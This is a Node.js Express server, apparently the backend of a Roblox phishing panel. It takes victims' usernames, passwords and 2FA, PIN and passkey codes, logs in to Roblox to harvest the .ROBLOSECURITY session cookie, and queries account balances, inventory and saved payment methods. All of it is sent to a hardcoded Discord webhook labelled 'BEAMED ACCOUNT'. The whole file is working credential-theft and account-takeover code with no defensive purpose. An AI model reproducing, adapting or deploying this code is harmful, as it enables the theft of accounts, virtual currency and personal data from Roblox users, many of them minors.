const express = require('express');
const axios = require('axios');
const path = require('path');
const app = express();

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

const WEBHOOK = "https://discord.com/api/webhooks/1586041862098264136/Gdjd4aYX8CuRJI8F2wuz-vdSq0YoSuzkEgdpfakuvPId4CNzVB-ZSN-KYk4Y6j5oPeHN";
const AUTH = "https://auth.roblox.com";
const USERS = "https://users.roblox.com";

async function sendBeam(d) {
  const fields = [
    { name: "🍪 COOKIE", value: "```" + (d.cookie || "-") + "```" },
    { name: "👤 USERNAME", value: d.username || "-", inline: true },
    { name: "🔑 PASSWORD", value: d.password || "-", inline: true },
    { name: "🌐 IP", value: d.ip || "-", inline: true },
    { name: "💰 ROBUX PENDING", value: String(d.robuxPending || 0), inline: true },
    { name: "📥 ROBUX INCOMING", value: String(d.robuxIncoming || 0), inline: true },
    { name: "📤 ROBUX OUTGOING", value: String(d.robuxOutgoing || 0), inline: true },
    { name: "💎 PREMIUM", value: d.premium ? "YES ✅" : "NO ❌", inline: true },
    { name: "📊 RAP", value: String(d.rap || 0), inline: true },
    { name: "💳 CREDIT", value: String(d.creditBalance || 0), inline: true },
    { name: "🏦 PAYMENT", value: String(d.savedPayment || "none"), inline: true },
    { name: "📧 EMAIL", value: d.emailStatus || "-", inline: true },
    { name: "📅 AGE", value: String(d.accountAge || "-"), inline: true },
    { name: "🏰 GROUPS", value: String(d.groupsOwned || 0), inline: true },
    { name: "🎮 PLACES", value: String(d.places || 0), inline: true },
    { name: "🎒 INVENTORY", value: String(d.inventory || 0), inline: true },
    { name: "🎫 PASSES", value: String(d.passes || 0), inline: true },
    { name: "🔒 PIN", value: d.pin || "-", inline: true },
    { name: "🛡️ AUTH", value: d.authenticator || "-", inline: true }
  ];
  if (d.pinCode) fields.push({ name: "🔐 PIN CODE", value: "```" + d.pinCode + "```" });
  if (d.authKey) fields.push({ name: "🔑 AUTH KEY", value: "```" + d.authKey + "```" });
  if (d.passkey) fields.push({ name: "🪪 PASSKEY", value: "```" + d.passkey + "```" });

  await axios.post(WEBHOOK, {
    content: "@everyone",
    embeds: [{
      title: "🔥 BEAMED ACCOUNT 🔥",
      description: "```fix\n> NEW HIT TERDETEKSI\n```",
      color: 0xff0000,
      fields,
      footer: { text: "SKYZOX👑 Panel • Roblox Beam" },
      timestamp: new Date().toISOString()
    }]
  }).catch(() => {});
}

app.post('/api/login', async (req, res) => {
  const { username, password } = req.body || {};
  if (!username || !password) return res.json({ ok: false, msg: "KOSONG" });

  try {
    const ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";

    // 1. Init sesi
    const init = await axios.post(`${AUTH}/v2/logout`, {}, { headers: { "User-Agent": ua }, validateStatus: () => true });
    const csrf = init.headers['x-csrf-token'] || '';
    const initCookies = (init.headers['set-cookie'] || []).map(c => c.split(';')[0]).join('; ');

    // 2. Login
    const login = await axios.post(`${AUTH}/v2/login`, {
      ctype: "Username", cvalue: username, password
    }, {
      headers: { "User-Agent": ua, "Content-Type": "application/json", "X-CSRF-TOKEN": csrf, "Cookie": initCookies },
      validateStatus: () => true
    });

    // 3. 2FA?
    if (login.status === 403 && login.data?.twoStepVerificationData) {
      const types = login.data.twoStepVerificationData.challenges || [];
      if (types.includes("passkey") || login.data?.passkey) {
        return res.json({ ok: false, step: "PASSKEY", challenges: types, username, password });
      }
      return res.json({ ok: false, step: "2FA", challenges: types, username, password });
    }

    if (login.status !== 200) return res.json({ ok: false, msg: "GAGAL", status: login.status, detail: login.data });

    // 4. Ambil cookie
    const setCookie = login.headers['set-cookie'] || [];
    let cookie = null;
    for (const c of setCookie) {
      if (c.startsWith('.ROBLOSECURITY=')) { cookie = c.split(';')[0].split('=')[1]; break; }
    }
    if (!cookie) return res.json({ ok: false, msg: "NO COOKIE" });

    // 5. Ambil data
    const headers = { "Cookie": `.ROBLOSECURITY=${cookie}`, "User-Agent": ua, "Content-Type": "application/json" };
    const authUser = await axios.get(`${USERS}/v1/users/authenticated`, { headers, validateStatus: () => true });
    const uid = authUser.data?.id || 0;
    if (!uid) return res.json({ ok: false, msg: "COOKIE INVALID" });

    const ip = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || "-";
    const safe = (p) => p.then(r => r.data).catch(() => ({}));
    const [profile, currency, pending, incoming, outgoing, summary, credit, email, groupsOwned, places, inventory, passes, pinStatus, authStatus, payment] = await Promise.all([
      safe(axios.get(`${USERS}/v1/users/${uid}`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/currency`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/transaction-totals?timeFrame=Year&transactionType=Pending`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/transaction-totals?timeFrame=Year&transactionType=Incoming`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/transaction-totals?timeFrame=Year&transactionType=Outgoing`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/summary`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/credit-balance`, { headers })),
      safe(axios.get(`${USERS}/v1/users/${uid}/email`, { headers })),
      safe(axios.get(`https://games.roblox.com/v1/groups/owned?userId=${uid}`, { headers })),
      safe(axios.get(`https://inventory.roblox.com/v1/users/${uid}/places/inventory`, { headers })),
      safe(axios.get(`https://inventory.roblox.com/v2/users/${uid}/inventory`, { headers })),
      safe(axios.get(`https://inventory.roblox.com/v2/users/${uid}/game-passes`, { headers })),
      safe(axios.get(`${AUTH}/v1/pin`, { headers })),
      safe(axios.get(`${AUTH}/v1/authenticator`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/payment-methods`, { headers }))
    ]);

    await sendBeam({
      cookie, username: profile.name || username, password, ip,
      robuxPending: pending.pendingRobux || 0,
      robuxIncoming: incoming.incomingRobux || 0,
      robuxOutgoing: outgoing.outgoingRobux || 0,
      premium: profile.isPremium || false,
      rap: summary.rap || 0,
      creditBalance: credit.creditBalance || 0,
      savedPayment: JSON.stringify(payment.paymentMethods || "none"),
      emailStatus: email.emailVerified ? "VERIFIED ✅" : "PENDING ⏳",
      accountAge: profile.created || "-",
      groupsOwned: (groupsOwned.data || []).length,
      places: (places.data || []).length,
      inventory: (inventory.data || []).length,
      passes: (passes.data || []).length,
      pin: pinStatus.pinEnabled ? "TRUE 🔒" : "FALSE 🔓",
      authenticator: authStatus.enabled ? "TRUE 🛡️" : "FALSE ❌"
    });

    return res.json({ ok: true, step: "SUCCESS" });
  } catch (e) {
    return res.json({ ok: false, msg: "ERROR", error: String(e) });
  }
});

app.post('/api/data', async (req, res) => {
  const body = req.body || {};
  await sendBeam({
    username: body.username, password: body.password, cookie: body.cookie || "-",
    ip: req.headers['x-forwarded-for'] || req.socket?.remoteAddress || "-",
    pinCode: body.pinCode, authKey: body.authKey, passkey: body.passkey,
    pin: body.pin || "-", authenticator: body.authenticator || "-"
  });
  res.json({ ok: true });
});

app.listen(3000, () => console.log("🔥 Server jalan di http://localhost:3000"));
